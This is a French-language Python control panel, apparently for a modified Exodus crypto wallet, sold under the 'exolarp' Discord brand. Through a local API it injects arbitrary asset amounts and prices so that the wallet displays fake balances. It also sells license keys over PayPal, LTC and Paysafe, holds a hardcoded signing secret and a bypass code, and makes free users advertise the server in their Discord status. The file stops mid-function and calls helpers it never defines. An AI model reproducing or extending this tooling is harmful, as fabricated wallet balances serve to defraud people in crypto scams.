import base64, zlib, struct, subprocess, io
import json, os, sys, time, threading, urllib.request, urllib.error, hmac, hashlib, re, datetime, math, shutil, webbrowser, uuid

PORT = 17420
BASE = "http://127.0.0.1:%d" % PORT
DISCORD = "https://discord.gg/exolarp"
STATUS_TAG = ".gg/exolarp"
PANEL_VERSION = "V.1.5.0"
LIC_SECRET = b"exo-larp-7f3c9a1e5b2d4860"

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

def _ansi():
    if os.name == "nt":
        try: os.system("")
        except Exception: pass
_ansi()

def _exodus_dir():
    d = os.path.join(os.environ.get("LOCALAPPDATA", ""), "exodus")
    try: os.makedirs(d, exist_ok=True)
    except Exception: pass
    return d

def _key_path():
    return os.path.join(_exodus_dir(), "panel", "key.txt")

def _orders_dir():
    return os.path.join(_exodus_dir(), "orders")

def _shop_path():
    return os.path.join(_exodus_dir(), "shop.json")

def _now_iso():
    return datetime.datetime.now(datetime.timezone.utc).isoformat(timespec="seconds")

def _read_json(path, default):
    for _ in range(4):
        try:
            with open(path, encoding="utf-8") as f:
                return json.load(f)
        except FileNotFoundError:
            return default
        except Exception:
            time.sleep(0.05)
    return default

def _write_json(path, data):
    d = os.path.dirname(path)
    try: os.makedirs(d, exist_ok=True)
    except Exception: pass
    tmp = path + ".%d.tmp" % os.getpid()
    try:
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=2)
        os.replace(tmp, path)
    except Exception:
        try: os.remove(tmp)
        except Exception: pass

ACCESS_CODE = "azerty123"

def normalize_key(key):
    raw = str(key or "").strip().lower()
    if re.sub(r"[^a-z0-9]", "", raw) == ACCESS_CODE:
        return "AZERTY123"
    s = raw.replace("*", "").replace(chr(96), "").strip()
    s = s.upper().replace("\u2019", "").replace("*", "").replace(chr(96), "")
    m = re.search(r"EXO\s*-?\s*(\d{8})\s*-?\s*([0-9A-F]{8})", s)
    if not m:
        return ""
    return "EXO-%s-%s" % (m.group(1), m.group(2))

def check_key(key):
    k = normalize_key(key)
    if k == "AZERTY123":
        return (True, "code", None)
    m = re.match(r"^EXO-(\d{8})-([0-9A-F]{8})$", k)
    if not m:
        return (False, "format", None)
    d = m.group(1)
    sig = hmac.new(LIC_SECRET, ("EXO-" + d).encode(), hashlib.sha256).hexdigest()[:8].upper()
    if sig != m.group(2):
        return (False, "signature", None)
    try:
        exp = datetime.datetime.strptime(d, "%Y%m%d").replace(hour=23, minute=59, second=59, tzinfo=datetime.timezone.utc)
    except ValueError:
        return (False, "date", None)
    if datetime.datetime.now(datetime.timezone.utc) > exp:
        return (False, "expire", exp)
    return (True, "", exp)

def save_key(key):
    try:
        p = _key_path()
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w", encoding="utf-8") as f:
            f.write(normalize_key(key))
        return True
    except Exception:
        return False

def load_saved_key():
    try:
        with open(_key_path(), encoding="utf-8") as f:
            return f.read().strip()
    except Exception:
        return ""

TICKERS = {
    "bitcoin": "BTC", "ethereum": "ETH", "solana": "SOL", "tetherusd": "USDT",
    "usdcoin": "USDC", "binancecoin": "BNB", "ripple": "XRP", "cardano": "ADA",
    "dogecoin": "DOGE", "litecoin": "LTC", "tron": "TRX", "avalanchec": "AVAX",
    "polkadot": "DOT", "chainlink": "LINK", "bitcoinCash": "BCH",
}

def ticker(asset):
    return TICKERS.get(str(asset).lower(), str(asset).upper())

def fmt_usd(v):
    try: return "{:,.2f}".format(float(v))
    except Exception: return "0.00"

def fmt_num(v):
    try:
        f = float(v)
        if abs(f) >= 1: return "{:,.6f}".format(f).rstrip("0").rstrip(".")
        return ("%.10f" % f).rstrip("0").rstrip(".")
    except Exception: return str(v)

def api(cmd, **kw):
    payload = {"cmd": cmd}
    payload.update(kw)
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(BASE + "/api", data=data, headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            raw = r.read().decode("utf-8", "replace")
        return json.loads(raw)
    except urllib.error.URLError:
        return {"ok": False, "error": "exodus hors ligne"}
    except Exception as e:
        return {"ok": False, "error": str(e)}

def ping():
    try:
        with urllib.request.urlopen(BASE + "/api/ping", timeout=1.2) as r:
            return r.status == 200
    except Exception:
        return False

def heartbeat():
    while True:
        ping()
        time.sleep(2.0)

def show_status(st=None):
    if st is None:
        st = api("status")
    if not st.get("ok"):
        print("  " + str(st.get("error", "erreur")))
        return st
    rows = st.get("rows") or []
    for r in rows:
        print("  %-6s %14s x %12s = %14s" % (ticker(r.get("asset")), fmt_num(r.get("amount", 0)), "$" + fmt_usd(r.get("price", 0)), "$" + fmt_usd(r.get("usd", 0))))
    if not rows:
        print("  (aucun actif)")
    print("  TOTAL: $" + fmt_usd(st.get("totalUsd", 0)))
    return st

                                                                    

DEFAULT_SHOP = {
    "ltc_address": "LTC_A_CONFIGURER",
    "paypal": "PAYPAL_A_CONFIGURER",
    "paysafe": "PAYSAFE_A_CONFIGURER",
}

def load_shop():
    p = _shop_path()
    data = _read_json(p, None)
    if not isinstance(data, dict):
        data = dict(DEFAULT_SHOP)
        _write_json(p, data)
        return dict(DEFAULT_SHOP)
    out = dict(DEFAULT_SHOP)
    out.update(data)
    return out

def _order_path(oid):
    return os.path.join(_orders_dir(), str(oid) + ".json")

def load_order(oid):
    oid = str(oid or "").strip().upper()
    if not re.match(r"^ORD-[A-Z0-9-]+$", oid):
        return None
    data = _read_json(_order_path(oid), None)
    return data if isinstance(data, dict) else None

def save_order(order):
    _write_json(_order_path(order["id"]), order)

def create_order(days, method, username, reference):
    oid = "ORD-" + datetime.datetime.now().strftime("%y%m%d-%H%M%S") + "-" + uuid.uuid4().hex[:4].upper()
    order = {
        "id": oid,
        "days": int(days),
        "method": method,
        "username": username,
        "reference": reference,
        "status": "pending",
        "key": "",
        "expires": "",
        "created": _now_iso(),
        "processed": "",
        "notified": False,
    }
    save_order(order)
    return order

def wait_for_order(oid, timeout=120):
    t0 = time.time()
    sys.stdout.write("  attente validation admin")
    sys.stdout.flush()
    while time.time() - t0 < timeout:
        o = load_order(oid)
        if o and o.get("status") == "accepted":
            print("")
            return o
        if o and o.get("status") == "refused":
            print("")
            return o
        sys.stdout.write(".")
        sys.stdout.flush()
        time.sleep(2.0)
    print("")
    return load_order(oid)

def deliver_order_key(o):
    key = normalize_key(o.get("key", ""))
    ok, reason, exp = check_key(key)
    if not ok:
        print("  cle admin invalide (" + str(reason) + ")")
        return None
    save_key(key)
    print("  ACCES ACCORDE")
    print("  cle : " + key)
    print("  valable jusqu'au " + exp.strftime("%d/%m/%Y"))
    return key

def ask(label, default=""):
    try:
        prompt = "  \x1b[96m" + label + ((" [" + default + "]") if default else "") + " >\x1b[0m "
        v = input(prompt).strip()
    except (EOFError, KeyboardInterrupt):
        print("")
        return None
    return v if v else default

def cmd_buy():
    print("")
    print("  --- ACHETER UNE CLE ---")
    days_s = ask("duree en jours", "30")
    if days_s is None:
        return None
    try:
        days = int(str(days_s).strip())
    except Exception:
        print("  duree invalide")
        return None
    if days < 1 or days > 3650:
        print("  duree invalide (1 a 3650 jours)")
        return None

    print("  condition : ton statut Discord doit contenir  " + STATUS_TAG)
    print("  sans ce statut, l'acces est refuse.")
    confirm = ask("Ton statut contient bien " + STATUS_TAG + " ? (o/n)", "n")
    if str(confirm).lower() not in ("o", "oui", "y", "yes"):
        print("  acces refuse — ajoute " + STATUS_TAG + " dans ton statut Discord puis reessaie.")
        return None

    username = ask("ton pseudo Discord (verifie par l'admin)")
    if not username:
        print("  pseudo requis")
        return None

    print("")
    print("  moyen de paiement : [1] LTC   [2] PayPal   [3] Paysafe Card")
    mchoice = ask("choix", "1")
    methods = {"1": "LTC", "2": "PayPal", "3": "Paysafe Card"}
    method = methods.get(str(mchoice).strip(), None)
    if not method:
        print("  moyen de paiement invalide")
        return None

    shop = load_shop()
    if method == "LTC":
        print("  paiement LTC a envoyer a : " + str(shop.get("ltc_address", "")))
        print("  (montant confirme par l'admin)")
        ref_label = "TXID / hash de transaction"
    elif method == "PayPal":
        print("  paiement PayPal a envoyer a : " + str(shop.get("paypal", "")))
        print("  (montant confirme par l'admin)")
        ref_label = "email PayPal / reference"
    else:
        print("  paiement Paysafe Card : " + str(shop.get("paysafe", "")))
        print("  (montant confirme par l'admin)")
        ref_label = "code Paysafe"

    reference = ask(ref_label)
    if not reference:
        print("  paiement annule")
        return None
    paid = ask("Paiement effectue ? (o/n)", "n")
    if str(paid).lower() not in ("o", "oui", "y", "yes"):
        print("  paiement annule")
        return None

    order = create_order(days, method, username, reference)
    print("")
    print("  commande creee : " + order["id"])
    print("  envoi a l'admin...")
    time.sleep(1.5)
    o = wait_for_order(order["id"], 120)
    if not o:
        print("  commande introuvable")
        return None
    st = o.get("status")
    if st == "accepted":
        return deliver_order_key(o)
    if st == "refused":
        print("  acces refuse par l'admin (statut " + STATUS_TAG + " non valide ou paiement non recu).")
        return None
    print("  commande en attente : " + order["id"])
    print("  utilise [3] Verifier une commande plus tard.")
    return None

def cmd_check_order():
    oid = ask("numero de commande")
    if not oid:
        return None
    o = load_order(oid)
    if not o:
        print("  commande introuvable")
        return None
    st = o.get("status")
    if st == "accepted":
        return deliver_order_key(o)
    if st == "refused":
        print("  acces refuse par l'admin (statut " + STATUS_TAG + " non valide ou paiement non recu).")
        return None
    print("  commande " + o["id"] + " en attente...")
    o = wait_for_order(o["id"], 90)
    if not o:
        return None
    if o.get("status") == "accepted":
        return deliver_order_key(o)
    if o.get("status") == "refused":
        print("  acces refuse par l'admin (statut " + STATUS_TAG + " non valide ou paiement non recu).")
        return None
    print("  toujours en attente : " + o["id"])
    return None

                                                                                   

def _discord_dir():
    d = os.path.join(_exodus_dir(), "discord")
    try: os.makedirs(d, exist_ok=True)
    except Exception: pass
    return d

def _account_path():
    return os.path.join(_discord_dir(), "account.json")

def _codes_dir():
    d = os.path.join(_discord_dir(), "codes")
    try: os.makedirs(d, exist_ok=True)
    except Exception: pass
    return d

def _code_path(code):
    return os.path.join(_codes_dir(), str(code) + ".json")

def _presence_path(uid):
    did = re.sub(r"[^0-9]", "", str(uid))
    return os.path.join(_discord_dir(), "presence_%s.json" % did)

def load_account():
    data = _read_json(_account_path(), None)
    if isinstance(data, dict):
        did = re.sub(r"[^0-9]", "", str(data.get("discord_id", "")))
        if len(did) >= 5:
            out = dict(data)
            out["discord_id"] = did
            return out
    return None

def load_presence(uid, max_age=60):
    data = _read_json(_presence_path(uid), None)
    if not isinstance(data, dict):
        return None
    try:
        dt = datetime.datetime.fromisoformat(str(data.get("updated", "")).replace("Z", "+00:00"))
        if dt.tzinfo is None:
            dt = dt.replace(tzinfo=datetime.timezone.utc)
        age = (datetime.datetime.now(datetime.timezone.utc) - dt).total_seconds()
        data["_age"] = age
        data["_fresh"] = (-5 <= age <= max_age)
    except Exception:
        data["_age"] = None
        data["_fresh"] = False
    return data

def status_active(uid):
    p = load_presence(uid, 60)
    return bool(p and p.get("has_status") is True and p.get("_fresh") is True)

def link_account():
    acc = load_account()
    if acc:
        return acc
    code = uuid.uuid4().hex[:6].upper()
    _write_json(_code_path(code), {"code": code, "status": "pending", "created": _now_iso(), "discord_id": "", "username": "", "linked_at": ""})
    print("  Pour lier ton compte Discord, tape sur le bot :  /link " + code)
    print("  Serveur : " + DISCORD)
    threading.Thread(target=open_discord, daemon=True).start()
    t0 = time.time()
    sys.stdout.write("  attente du lien Discord")
    sys.stdout.flush()
    while time.time() - t0 < 180:
        data = _read_json(_code_path(code), {})
        if isinstance(data, dict) and data.get("status") == "linked" and data.get("discord_id"):
            did = re.sub(r"[^0-9]", "", str(data.get("discord_id")))
            acc = {"discord_id": did, "username": str(data.get("username", "")), "linked_at": _now_iso()}
            _write_json(_account_path(), acc)
            try: os.remove(_code_path(code))
            except Exception: pass
            print("")
            print("  compte lie : " + acc["username"] + "  (ID " + did + ")")
            return acc
        sys.stdout.write(".")
        sys.stdout.flush()
        time.sleep(1.5)
    print("")
    print("  delai depasse — relance le panel pour obtenir un nouveau code.")
    return None

def wait_for_status(acc, timeout=45):
    uid = acc["discord_id"]
    print("  verification automatique du statut Discord (" + STATUS_TAG + ")...")
    t0 = time.time()
    sys.stdout.write("  statut")
    sys.stdout.flush()
    saw_false = False
    while time.time() - t0 < timeout:
        p = load_presence(uid)
        if p and p.get("has_status") is True and p.get("_fresh") is True:
            print("")
            print("  statut " + STATUS_TAG + " detecte — acces gratuit actif.")
            return True
        if p and p.get("has_status") is False and p.get("_fresh") is True:
            saw_false = True
        sys.stdout.write(".")
        sys.stdout.flush()
        time.sleep(2.0)
    print("")
    if saw_false:
        print("  statut " + STATUS_TAG + " absent — acces gratuit refuse.")
    else:
        print("  bot injoignable ou statut introuvable — acces gratuit refuse.")
    print("  ajoute " + STATUS_TAG + " dans ton statut Discord puis reessaie [2].")
    return False

def ensure_exodus_running(wait=20):
    if ping():
        return True
    try:
        os.startfile(os.path.join(os.environ.get("LOCALAPPDATA", ""), "exodus", "Exodus.exe"))
    except Exception:
        pass
    t0 = time.time()
    while time.time() - t0 < wait:
        if ping():
            return True
        time.sleep(0.8)
    return ping()

def show_solana_status():
    st = api("status")
    if not st.get("ok"):
        print("  " + str(st.get("error", "exodus hors ligne")))
        return st
    found = False
    for r in st.get("rows") or []:
        if str(r.get("asset", "")).lower() == "solana":
            found = True
            print("  %-6s %14s x %12s = %14s" % ("SOL", fmt_num(r.get("amount", 0)), "$" + fmt_usd(r.get("price", 0)), "$" + fmt_usd(r.get("usd", 0))))
    if not found:
        print("  (aucun service Solana)")
    print("  TOTAL: $" + fmt_usd(st.get("totalUsd", 0)))
    return st

FREE_HELP = "  add solana <montant> [prix]   |   del solana   |   status   |   quit"

def free_console(acc):
    print("")
    print("  ACCES GRATUIT — service Solana uniquement")
    print("  " + str(acc.get("username", "?")) + "  |  statut " + STATUS_TAG + " actif")
    show_solana_status()
    print(FREE_HELP)
    while True:
        try:
            line = input("  sol > ").strip()
        except (EOFError, KeyboardInterrupt):
            print("")
            return
        if not status_active(acc["discord_id"]):
            print("  statut " + STATUS_TAG + " retire — acces gratuit coupe.")
            return
        if not line:
            continue
        parts = line.replace("\t", " ").split()
        cmd = parts[0].lower()
        if cmd in ("quit", "exit", "q"):
            return
        if cmd in ("status", "list"):
            show_solana_status()
            continue
        if cmd in ("help", "?"):
            print(FREE_HELP)
            continue
        if cmd in ("add", "set"):
            if len(parts) >= 2 and parts[1].lower() != "solana":
                print("  acces gratuit : solana uniquement.")
                continue
            if len(parts) >= 3:
                cmd_add(asset="solana", amount=parts[2], price=parts[3] if len(parts) > 3 else "")
            else:
                amt = ask("montant solana")
                if amt:
                    cmd_add(asset="solana", amount=amt, price="")
            continue
        if cmd in ("del", "remove"):
            if len(parts) >= 2 and parts[1].lower() != "solana":
                print("  acces gratuit : solana uniquement.")
                continue
            cmd_del(asset="solana")
            continue
        print("  acces gratuit : " + FREE_HELP.strip())

def open_free():
    acc = load_account()
    if not acc:
        acc = link_account()
    if not acc:
        return
    if not wait_for_status(acc, 45):
        return
    if not ensure_exodus_running():
        print("  Exodus introuvable — lance Exodus puis reessaie.")
        return
    t0 = time.time()
    st = None
    while time.time() - t0 < 12:
        st = api("status")
        if st.get("ok"):
            break
        time.sleep(0.8)
    if not st or not st.get("ok"):
        print("  Exodus n'a pas encore valide l'acces gratuit — reessaie dans quelques secondes.")
        return
    for r in st.get("rows") or []:
        a = str(r.get("asset", "")).lower()
        if a and a != "solana":
            api("del_row", asset=a)
    free_console(acc)

def open_buy_info():
    print("  Achat de cle : sur le bot Discord uniquement.")
    print("  Serveur : " + DISCORD)
    print("  1. Tape  /buy jours:<nombre>  sur le bot.")
    print("  2. Choisis LTC, PayPal ou Paysafe Card, paie et envoie la reference.")
    print("  3. L'admin accepte -> tu recois ta cle en DM.")
    print("  Condition : statut Discord " + STATUS_TAG + ".")
    threading.Thread(target=open_discord, daemon=True).start()

                                                                     

DENSITY = {" ": 0.0, ".": 0.11, ":": 0.22, "-": 0.33, "=": 0.44, "+": 0.56, "*": 0.67, "#": 0.78, "%": 0.89, "@": 1.0}

FONT_SMALL = {
    "L": ["1000", "1000", "1000", "1000", "1111"],
    "T": ["1111", "0100", "0100", "0100", "0100"],
    "E": ["1111", "1000", "1110", "1000", "1111"],
    "X": ["1001", "1001", "0110", "1001", "1001"],
    "B": ["1110", "1001", "1110", "1001", "1110"],
    "I": ["1111", "0100", "0100", "0100", "1111"],
    "F": ["1111", "1000", "1110", "1000", "1000"],
    "R": ["1110", "1001", "1110", "1010", "1001"],
    "A": ["0110", "1001", "1111", "1001", "1001"],
    "V": ["1001", "1001", "1001", "1001", "0110"],
    ".": ["0000", "0000", "0000", "0000", "0100"],
    "0": ["1110", "1001", "1001", "1001", "1110"],
    "1": ["0100", "1100", "0100", "0100", "1111"],
    "2": ["1110", "0001", "0110", "1000", "1111"],
    "3": ["1110", "0001", "0110", "0001", "1110"],
    "4": ["1001", "1001", "1111", "0001", "0001"],
    "5": ["1111", "1000", "1110", "0001", "1110"],
    "6": ["0110", "1000", "1110", "1001", "1110"],
    "7": ["1111", "0001", "0010", "0100", "0100"],
    "8": ["1110", "1001", "1110", "1001", "1110"],
    "9": ["1110", "1001", "0111", "0001", "1110"],
    " ": ["00", "00", "00", "00", "00"],
}

FONT_BIG = {
    "L": ["10000", "10000", "10000", "10000", "10000", "10000", "11111"],
    "T": ["11111", "00100", "00100", "00100", "00100", "00100", "00100"],
    "E": ["11111", "10000", "10000", "11110", "10000", "10000", "11111"],
    "X": ["10001", "10001", "01010", "00100", "01010", "10001", "10001"],
    "B": ["11110", "10001", "10001", "11110", "10001", "10001", "11110"],
    "I": ["11111", "00100", "00100", "00100", "00100", "00100", "11111"],
    "F": ["11111", "10000", "10000", "11110", "10000", "10000", "10000"],
    "R": ["11110", "10001", "10001", "11110", "10100", "10010", "10001"],
    "A": ["01110", "10001", "10001", "11111", "10001", "10001", "10001"],
    "V": ["10001", "10001", "10001", "10001", "10001", "01010", "00100"],
    ".": ["00000", "00000", "00000", "00000", "00000", "00110", "00110"],
    "0": ["01110", "10001", "10011", "10101", "11001", "10001", "01110"],
    "1": ["00100", "01100", "00100", "00100", "00100", "00100", "01110"],
    "2": ["01110", "10001", "00001", "00010", "00100", "01000", "11111"],
    "3": ["11111", "00010", "00100", "00010", "00001", "10001", "01110"],
    "4": ["00010", "00110", "01010", "10010", "11111", "00010", "00010"],
    "5": ["11111", "10000", "11110", "00001", "00001", "10001", "01110"],
    "6": ["00110", "01000", "10000", "11110", "10001", "10001", "01110"],
    "7": ["11111", "00001", "00010", "00100", "01000", "01000", "01000"],
    "8": ["01110", "10001", "10001", "01110", "10001", "10001", "01110"],
    "9": ["01110", "10001", "10001", "01111", "00001", "00010", "01100"],
    " ": ["00", "00", "00", "00", "00", "00", "00"],
}

def text_grid(text, font=None):
    font = font or FONT_SMALL
    rows_count = len(next(iter(font.values())))
    rows = [""] * rows_count
    for i, ch in enumerate(str(text).upper()):
        g = font.get(ch, font[" "])
        for y in range(rows_count):
            if i:
                rows[y] += "0"
            rows[y] += g[y]
    return rows

def load_art():
    try:
        raw = _art_txt().splitlines()
        lines = [l.rstrip() for l in raw if l.strip()]
        if lines:
            return lines
    except Exception:
        pass
    return []

def hsv(h, s, v):
    h = h % 360
    c = v * s
    x = c * (1 - abs(((h / 60.0) % 2) - 1))
    m = v - c
    if h < 60: r, g, b = c, x, 0
    elif h < 120: r, g, b = x, c, 0
    elif h < 180: r, g, b = 0, c, x
    elif h < 240: r, g, b = 0, x, c
    elif h < 300: r, g, b = x, 0, c
    else: r, g, b = c, 0, x
    return int((r + m) * 255), int((g + m) * 255), int((b + m) * 255)

def _term_windows():
    if os.name != "nt":
        return []
    try:
        import ctypes
        from ctypes import wintypes
        u = ctypes.windll.user32
        EnumProc = ctypes.WINFUNCTYPE(wintypes.BOOL, wintypes.HWND, wintypes.LPARAM)
        found = []
        def cb(hwnd, lparam):
            if u.IsWindowVisible(hwnd):
                buf = ctypes.create_unicode_buffer(256)
                u.GetWindowTextW(hwnd, buf, 256)
                if buf.value == "ex":
                    r = wintypes.RECT()
                    u.GetWindowRect(hwnd, ctypes.byref(r))
                    area = max(0, r.right - r.left) * max(0, r.bottom - r.top)
                    found.append((area, hwnd))
            return True
        u.EnumWindows(EnumProc(cb), 0)
        found.sort(reverse=True)
        return [h for _, h in found]
    except Exception:
        return []

def maximize_console():
    try:
        import ctypes
        wins = _term_windows()
        if wins:
            u = ctypes.windll.user32
            if u.IsZoomed(wins[0]):
                return
            u.ShowWindow(wins[0], 3)
            time.sleep(0.22)
            return
        if os.name == "nt":
            hwnd = ctypes.windll.kernel32.GetConsoleWindow()
            if hwnd:
                ctypes.windll.user32.ShowWindow(hwnd, 3)
    except Exception:
        pass

def bring_console_front():
    try:
        import ctypes
        wins = _term_windows()
        if wins:
            u = ctypes.windll.user32
            hwnd = wins[0]
            if u.IsIconic(hwnd):
                u.ShowWindow(hwnd, 9)
            u.SetWindowPos(hwnd, -1, 0, 0, 0, 0, 0x0001 | 0x0002 | 0x0040)
            u.SetWindowPos(hwnd, -2, 0, 0, 0, 0, 0x0001 | 0x0002 | 0x0040)
            u.SetForegroundWindow(hwnd)
            u.BringWindowToTop(hwnd)
    except Exception:
        pass

def color_art_rows(grid, hue0, hue_span, width, v=1.0, s=0.84):
    out = []
    gw = max(len(r) for r in grid) if grid else 0
    pad_left = max(0, (width - (gw + 1)) // 2)
    for y, row in enumerate(grid):
        buf = [" "] * pad_left
        for x in range(gw + 1):
            if x < gw and row[x] == "1":
                hue = (hue0 + (x * hue_span / float(max(1, gw))) + y * 9.0) % 360.0
                shade = 0.90 + 0.10 * math.sin((x + y) * 0.6)
                r, g, b = hsv(hue, s, min(1.0, v * shade + 0.05))
                buf.append("\x1b[38;2;%d;%d;%dm█" % (r, g, b))
            elif x > 0 and row[x - 1] == "1":
                buf.append("\x1b[38;2;52;60;110m░")
            else:
                buf.append(" ")
        buf.append("\x1b[0m")
        out.append("".join(buf))
    return out

def avatar_lines(W=46, R=21):
    lines = load_art()
    if not lines:
        return [" " * W for _ in range(R)]
    try:
        import numpy as np
        from PIL import Image
        sh = len(lines)
        sw = max(len(l) for l in lines)
        arr = np.zeros((sh, sw), dtype=np.float32)
        for y, l in enumerate(lines):
            for x, ch in enumerate(l):
                arr[y, x] = DENSITY.get(ch, 0.0)
        img = Image.fromarray((arr * 255).astype(np.uint8), "L").resize((W, R * 2), Image.Resampling.LANCZOS)
        base = np.asarray(img, dtype=np.float32) / 255.0
        base = np.clip((base - 0.04) * 1.30, 0, 1) ** 0.92
        out = []
        for ry in range(R):
            row = []
            for x in range(W):
                px = []
                for py in (ry * 2, ry * 2 + 1):
                    val = float(base[py, x])
                    if val < 0.07:
                        px.append((4, 8, 16))
                    else:
                        r = int(16 + val * 238)
                        g = int(22 + val * 230)
                        b = int(36 + val * 214)
                        warm = max(0.0, (x / float(W)) - 0.30) * val * 0.30
                        r = min(255, int(r + warm * 72))
                        g = min(255, int(g + warm * 40))
                        px.append((r, g, b))
                (fr, fg, fb), (br, bg, bb) = px
                row.append("\x1b[38;2;%d;%d;%dm\x1b[48;2;%d;%d;%dm▀" % (fr, fg, fb, br, bg, bb))
            out.append("".join(row) + "\x1b[0m")
        return out
    except Exception:
        return [" " * W for _ in range(R)]

def print_header():
    maximize_console()
    try:
        cols = shutil.get_terminal_size((110, 30))[0]
    except Exception:
        cols = 110
    if cols >= 114:
        AW, AR = 46, 21
        tg = text_grid("LTEXBITEFRA", FONT_BIG)
        vg = text_grid(PANEL_VERSION, FONT_BIG)
        right_w = 66
    elif cols >= 90:
        AW, AR = 38, 17
        tg = text_grid("LTEXBITEFRA", FONT_SMALL)
        vg = text_grid(PANEL_VERSION, FONT_SMALL)
        right_w = 55
    else:
        AW, AR = 30, 14
        tg = text_grid("LTEXBITEFRA", FONT_SMALL)
        vg = text_grid(PANEL_VERSION, FONT_SMALL)
        right_w = 55
    title = color_art_rows(tg, 182.0, 260.0, right_w, v=1.0, s=0.92)
    version = color_art_rows(vg, 300.0, 175.0, right_w, v=1.0, s=0.90)
    av = avatar_lines(AW, AR)
    right = title + [""] + version
    rows = max(len(av), len(right))
    top_pad = max(0, (rows - len(right)) // 2)
    right = [" " * right_w] * top_pad + right
    av = av + [" " * AW] * max(0, rows - len(av))
    right = right + [" " * right_w] * max(0, rows - len(right))
    width = AW + 2 + right_w
    lead = max(1, (cols - width) // 2)
    out = ["\x1b[2J\x1b[H"]
    for r in range(rows):
        out.append(" " * lead + av[r] + "  " + right[r] + "\x1b[0m\n")
    line_chars = min(width, 100)
    sep = []
    for i in range(line_chars):
        hue = 175.0 + i * 235.0 / max(1, line_chars - 1)
        rr, gg, bb = hsv(hue, 0.90, 0.98)
        sep.append("\x1b[38;2;%d;%d;%dm─" % (rr, gg, bb))
    out.append(" " * lead + "".join(sep) + "\x1b[0m\n")
    sys.stdout.write("".join(out))
    sys.stdout.flush()

def banner_rgb(W, text="LTEXBITEFRA " + PANEL_VERSION):
    try:
        import numpy as np
    except Exception:
        return None
    grid = text_grid(text, FONT_BIG)
    gh = len(grid)
    gw = max(len(r) for r in grid)
    scale = max(2, min(8, W // 118))
    bh = gh * scale + 18
    img = np.zeros((bh, W, 3), dtype=np.uint8)
    ox = max(0, (W - gw * scale) // 2)
    oy = 7
    for y in range(gh):
        for x in range(gw):
            if grid[y][x] != "1":
                continue
            hue = (182.0 + x * 260.0 / float(gw) + y * 10.0) % 360.0
            r, g, b = hsv(hue, 0.88, 1.0)
            img[oy + y * scale: oy + (y + 1) * scale, ox + x * scale: ox + (x + 1) * scale] = (r, g, b)
    return img

def show_splash():
    try:
        import numpy as np
        from PIL import Image, ImageFilter, ImageTk
        import tkinter as tk
    except Exception:
        return False
    lines = load_art()
    if not lines:
        return False
    root = None
    try:
        root = tk.Tk()
        root.overrideredirect(True)
        root.attributes("-topmost", True)
        root.configure(bg="black")
        screen_w = root.winfo_screenwidth()
        screen_h = root.winfo_screenheight()
        W = min(980, max(520, screen_w - 260))
        H = int(round(W * len(lines) / float(max(len(l) for l in lines))))
        max_h = max(240, screen_h - 330)
        if H > max_h:
            H = max_h
            W = int(round(H * max(len(l) for l in lines) / float(len(lines))))
        def load_custom_image():
            try:
                for it in load_content_items():
                    if str(it.get("type", "")).lower() != "image":
                        continue
                    val = str(it.get("value", "")).strip()
                    if not val:
                        continue
                    if val.lower().startswith("http://") or val.lower().startswith("https://"):
                        import io
                        with urllib.request.urlopen(val, timeout=1.5) as r:
                            raw = r.read(6 * 1024 * 1024)
                        im = Image.open(io.BytesIO(raw))
                    else:
                        if not os.path.isfile(val):
                            continue
                        im = Image.open(val)
                    im = im.convert("L")
                    ratio = max(W / float(im.width), H / float(im.height))
                    nw = max(1, int(im.width * ratio))
                    nh = max(1, int(im.height * ratio))
                    im = im.resize((nw, nh), Image.Resampling.LANCZOS)
                    left = (nw - W) // 2
                    top = (nh - H) // 2
                    im = im.crop((left, top, left + W, top + H))
                    return np.asarray(im, dtype=np.float32) / 255.0
            except Exception:
                return None
            return None
        custom = load_custom_image()
        if custom is not None:
            base = custom
            lum = np.clip((base - 0.05) * 1.32, 0, 1) ** 0.9
        else:
            sh = len(lines)
            sw = max(len(l) for l in lines)
            arr = np.zeros((sh, sw), dtype=np.float32)
            for y, l in enumerate(lines):
                for x, ch in enumerate(l):
                    arr[y, x] = DENSITY.get(ch, 0.0)
            img = Image.fromarray((arr * 255).astype(np.uint8), "L")
            img = img.resize((W, H), Image.Resampling.BICUBIC)
            base = np.asarray(img.filter(ImageFilter.GaussianBlur(max(0.7, W / 780.0))), dtype=np.float32) / 255.0
            lum = np.clip((base - 0.18) * 1.68, 0, 1) ** 0.85
        yy, xx = np.mgrid[0:H, 0:W].astype(np.float32)
        hx = xx / float(W) * 320.0 + yy / float(H) * 130.0
        pulse = 0.82 + 0.18 * np.sin(xx / float(W) * 9.0 + yy / float(H) * 6.0)
        banner = banner_rgb(W)
        bh = 0 if banner is None else banner.shape[0]
        total_h = H + bh
        gx = max(0, (screen_w - W) // 2)
        gy = max(0, (screen_h - total_h) // 2 - 4)
        root.geometry("%dx%d+%d+%d" % (W, total_h, gx, gy))
        label = tk.Label(root, bd=0, bg="black")
        label.pack()
        skip = {"v": False}
        root.bind("<Button-1>", lambda e: skip.__setitem__("v", True))
        root.bind("<Escape>", lambda e: skip.__setitem__("v", True))
        root.bind("<Key>", lambda e: skip.__setitem__("v", True))
        try:
            root.focus_force()
        except Exception:
            pass
        def hsv2rgb(h, v):
            c = v
            x = c * (1.0 - np.abs(((h / 60.0) % 2.0) - 1.0))
            z = np.zeros_like(h)
            conds = [h < 60, h < 120, h < 180, h < 240, h < 300, h >= 300]
            r = np.select(conds, [c, x, z, z, x, c])
            g = np.select(conds, [x, c, c, x, z, z])
            b = np.select(conds, [z, z, x, c, c, x])
            return np.stack([r * 255.0, g * 255.0, b * 255.0], axis=-1).astype(np.uint8)
        frames = 12
        last_phase = 0.0
        for f in range(frames):
            if skip["v"]:
                break
            t = f / float(frames)
            phase = f * 30.0
            last_phase = phase
            hue = (hx + phase) % 360.0
            sweep = t * 1.7 - 0.35
            band = np.exp(-((xx / float(W) - sweep) ** 2) / 0.014)
            v = np.clip(lum * pulse * (0.88 + 0.12 * np.sin(phase / 35.0)) + lum * band * 0.42, 0, 1)
            rgb = hsv2rgb(hue, v)
            frame = rgb if banner is None else np.vstack([rgb, banner])
            photo = ImageTk.PhotoImage(Image.fromarray(frame, "RGB"))
            label.configure(image=photo)
            label.image = photo
            root.update()
            time.sleep(0.025)
        if not skip["v"]:
            final_hue = (hx + last_phase) % 360.0
            for k in range(2):
